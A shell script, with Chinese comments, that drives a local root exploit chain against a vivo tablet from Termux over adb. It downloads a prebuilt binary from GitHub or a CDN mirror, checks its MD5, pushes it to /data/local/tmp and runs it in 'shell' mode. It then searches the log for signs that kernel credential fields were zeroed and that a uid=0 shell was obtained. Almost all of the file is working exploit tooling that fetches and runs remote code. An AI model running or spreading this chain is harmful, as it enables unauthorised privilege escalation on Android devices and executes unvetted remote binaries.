#!/data/data/com.termux/files/usr/bin/sh
# go_root13.sh -- iPA2453：跑 timer_vivo13（原始 CVE-2026-98260 section C 链）
#
#   bash go_root13.sh                 # 全流程（默认先重启一次）
#   SKIP_REBOOT=1 bash go_root13.sh   # 不重启，直接跑
#
# v13 = v12 + 握手修正 + 失败自愈重试；运行模式从 fake 换成 shell（原始链）。
# 只需要平板上的 Termux + adb（无线调试连自己）。

set -u

BIN=timer_vivo13
MD5=d5b7c08b9096e5ed988ad0cf7894e2c0
URL=https://raw.githubusercontent.com/GSvegetable/TimerRoot-vivo/main/ipa2453/timer_vivo13
URL2=https://cdn.jsdelivr.net/gh/GSvegetable/TimerRoot-vivo@main/ipa2453/timer_vivo13
D=/data/local/tmp
CONF=$D/timer.conf
LOG=$D/timer_last.log
PROOF=$D/root_proof.txt
STEP=$D/child_step.txt
HERE="$(cd "$(dirname "$0")" && pwd)"

say() { printf '\n=== %s ===\n' "$*"; }

say "0/7  adb 连接"
adb get-state >/dev/null 2>&1 || { echo "[!] adb 没连上"; exit 1; }

say "1/7  写入 conf"
if [ -f "$HERE/timer.conf" ]; then
    adb push "$HERE/timer.conf" "$CONF" >/dev/null && echo "[+] 已推送 timer.conf"
else
    echo "[!] 缺 timer.conf"; exit 1
fi
adb shell "cat $CONF" | grep -E '^(cred_req|cred_alloc|cred_size|cred_uid_off|cred_euid_off|cred_cap_off|timer_site|copy_process_low21)' | sed 's/^/    /'

say "2/7  下载并校验 $BIN"
if [ ! -f "$HERE/$BIN" ] || [ "$(md5sum "$HERE/$BIN" | cut -d' ' -f1)" != "$MD5" ]; then
    curl -L --retry 3 -o "$HERE/$BIN" "$URL" || curl -L --retry 3 -o "$HERE/$BIN" "$URL2" || exit 1
fi
md5sum "$HERE/$BIN"
[ "$(md5sum "$HERE/$BIN" | cut -d' ' -f1)" = "$MD5" ] || { echo "[!] md5 不对，别跑"; exit 1; }

say "3/7  只读自检"
adb push "$HERE/$BIN" "$D/$BIN" >/dev/null
adb shell chmod 755 "$D/$BIN"
adb shell "$D/$BIN" --conf "$CONF" selfcheck 2>&1 | tail -45

say "4/7  重启（可选）"
if [ "${SKIP_REBOOT:-0}" = "1" ]; then
    echo "    SKIP_REBOOT=1 -> 不重启"
else
    adb reboot
    sleep 45
    i=0
    while [ $i -lt 30 ]; do
        [ "$(adb get-state 2>/dev/null)" = "device" ] && break
        sleep 2; i=$((i + 1))
    done
    echo "    adb state = $(adb get-state 2>/dev/null)"
fi
adb shell svc power stayon true
adb shell "rm -f $LOG $PROOF $STEP" >/dev/null 2>&1
adb push "$HERE/$BIN" "$D/$BIN" >/dev/null
adb shell chmod 755 "$D/$BIN"

say "5/7  执行（shell 模式 = 原始链）"
adb shell "$D/$BIN" --conf "$CONF" shell

say "6/7  取日志"
adb pull "$LOG" "$HERE/timer_last.log" >/dev/null 2>&1
adb shell "cat $PROOF 2>/dev/null" | sed 's/^/    proof: /'
adb shell "cat $STEP 2>/dev/null" | sed 's/^/    step : /'

say "7/7  判读"
grep -E '\[cred\]|child|plant|uid/gid|\[\+\]|\[!\]|\[v13\]' "$HERE/timer_last.log" | tail -60
echo
tail -30 "$HERE/timer_last.log"
echo
if grep -q 'child confirmed uid=0' "$HERE/timer_last.log"; then
    echo "[成功] 屏幕上的 # 就是 root：敲 id 看 uid=0(root)"
elif grep -q 'uid/gid block zeroed' "$HERE/timer_last.log"; then
    echo "[半程] cred 已清零但握手没走完：把 timer_last.log 全文发我"
elif grep -q 'recs=0' "$HERE/timer_last.log"; then
    echo "[仍卡在泄漏] 把 timer_last.log 全文发我"
else
    echo "[待判读] 把 timer_last.log 全文发我"
fi
